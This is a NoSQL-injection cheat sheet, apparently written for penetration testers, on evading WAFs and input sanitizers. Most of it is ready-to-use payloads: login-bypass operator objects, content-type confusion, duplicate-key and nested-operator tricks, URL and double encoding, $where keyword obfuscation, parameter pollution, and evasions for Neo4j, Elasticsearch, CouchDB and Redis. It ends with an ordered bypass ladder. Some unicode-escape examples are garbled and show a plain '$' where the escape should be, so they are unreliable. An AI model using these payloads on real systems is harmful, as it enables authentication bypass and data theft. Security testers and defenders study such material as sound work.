# WAF, Filter & Sanitizer Bypass

NoSQLi defenses are usually one of: a WAF pattern, a key sanitizer that strips/rejects
`$`-prefixed or dotted keys (`express-mongo-sanitize`, `mongoSanitize`, custom
`req.body` scrubbers), a type-cast layer, or a content-type check. Each has a bypass.
Climb one dimension at a time. Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha ·
`★` high-signal.

---

## §1 — Switch the body format / content-type ★

The highest-yield move. A filter wired for one representation misses the other.

**▸ JSON ↔ urlencoded.** A form-login that *also* accepts `application/json` lets you send
real operator objects; a JSON API that *also* accepts form-urlencoded lets you use bracket
notation that a JSON-only WAF rule never inspects.
```
Content-Type: application/json          {"username":{"$ne":null}}
Content-Type: application/x-www-form-urlencoded   username[$ne]=&password[$ne]=
```

**▸ Content-type confusion.** Send JSON bytes under `text/plain` or an odd charset so a
content-type-gated sanitizer/WAF skips the body but the framework still parses it.
```
Content-Type: text/plain

{"username":{"$ne":null},"password":{"$ne":null}}
```

**▸ Multipart / nested form.** Some stacks build nested objects from multipart field names
too (`username[$ne]`), evading body-pattern rules keyed on JSON or urlencoded.

---

## §2 — Defeat `$`-key stripping / sanitizers ★

Sanitizers that remove keys beginning with `$` (or containing `.`) have well-known gaps.

**▸ Nested / dotted-path operators.** If only *top-level* `$`-keys are scrubbed, hide the
operator one level down.
```json
{"user":{"name":{"$ne":null}}}        {"profile.role":{"$ne":"user"}}
```

**▸ Duplicate keys, last wins ★.** MongoDB (and many JSON parsers) keep the **last**
occurrence of a duplicated key. If the sanitizer inspects/strips based on the first, slip
the operator in a second copy.
```json
{"username":"admin","username":{"$ne":null}}
```

**▸ Array-wrap the operator.** `express-mongo-sanitize`-era bypasses: `$`-keys placed inside
arrays or via prototype-ish paths survive some scrubbers. Combine with `param[]`/`param[$op]`
coercion (`02` §G).

**▸ Operator with leading/trailing noise the scrubber mis-matches.** Where a regex expects
`^\$`, keys reconstructed by the parser (unicode-escaped, see §4) aren't recognized as
`$`-prefixed at scrub time but are at query time.

**▸ Unicode-escaped `$` in JSON.** `$` decodes to `$` *after* a naive string scan.
```json
{"username":{"$ne":null}}
```
⚑ Whether this works depends on parse order (scrub-then-parse vs parse-then-scrub) — test
both; it's a frequent real bug.

---

## §3 — Operator obfuscation & logic swaps

When a specific operator keyword is blacklisted, use an equivalent:
```
$ne null        →  $gt ""   /  $gte ""  /  $nin [known]  /  $not {$eq}
$or             →  $nor of negated clauses  /  $and chain
$where          →  $expr / $function (aggregation JS) where $where is blocked
$regex (string) →  {"$regex":"...","$options":"i"}  or  {"$regex":{"$regex":...}}   // nesting quirks
```
```json
{"username":{"$not":{"$eq":null}},"password":{"$gt":""}}
{"$expr":{"$eq":[1,1]}}
```

---

## §4 — Encoding tricks

**▸ URL-encode the structural chars** to pass path/key filters.
```
username%5B%24ne%5D=invalid          ( username[$ne]=invalid )
%24where                             ( $where )
```

**▸ Double URL-encoding** when a proxy decodes once and the app decodes twice.
```
username%255B%2524ne%255D=invalid
```

**▸ `$where`/JS keyword obfuscation.** Build identifiers so a regex WAF doesn't see the
sensitive word.
```js
this['pass'+'word'][0]=='a'
this[String.fromCharCode(112,97,115,115,119,111,114,100)]
```

**▸ `$regex` without the obvious anchors.** Use `$options`, character classes, or unanchored
patterns when `^`/`$` are filtered.
```json
{"password":{"$regex":"adm","$options":"i"}}
```

---

## §5 — Request-shape bypasses

**▸ Parameter pollution.** Send the key twice at the HTTP layer (`username=admin&username[$ne]=`);
the framework may merge into an object, the WAF sees two benign-looking params.

**▸ GraphQL / batching carriage.** Deliver the operator object in GraphQL `variables`
(typed `JSON` scalar) so a body-pattern WAF inspecting the `query` string sees nothing
(`../graphql` §2, §11). Alias/array batching puts many ops in one request the WAF rate/
anomaly rules never split.

**▸ Method flip.** A reflection/behaviour that only triggers on one method — try the
operator via `GET` bracket notation when `POST` JSON is filtered, and vice-versa.

---

## §6 — Engine-specific evasions

- **Neo4j Cypher:** inject unicode `\uXXXX` for keywords/structure (works Neo4j ≥4.2) to slip
  Cypher keyword filters.
- **Elasticsearch:** carry the script in a nested `sort._script`/`runtime_mappings` field a
  query-body WAF rule doesn't model.
- **CouchDB Mango:** the selector is just JSON — all JSON/`$`-key tricks above apply to
  `POST /_find`.
- **Redis:** CRLF (`%0d%0a`) is the structural separator — encode it per the transport that
  reaches the RESP connection.

---

## Bypass ladder (order to try)

```
1. operator object works as-is?                → done (no WAF, or it misses operators)
2. switch JSON ↔ urlencoded / content-type      → §1   (biggest win)
3. $-key stripped? nest it / dup-key / $   → §2
4. operator keyword blocked? swap equivalent     → §3
5. structural chars filtered? URL/double-encode  → §4
6. still blocked? GraphQL var / HPP / method flip→ §5
7. non-Mongo engine? engine-specific evasion     → §6
```

> ⚑ A payload that slips the WAF but doesn't change query behaviour is noise. Re-confirm the
> logic flip (auth state / result diff / timing) after each bypass, and keep every test
> within authorized scope and rate limits.
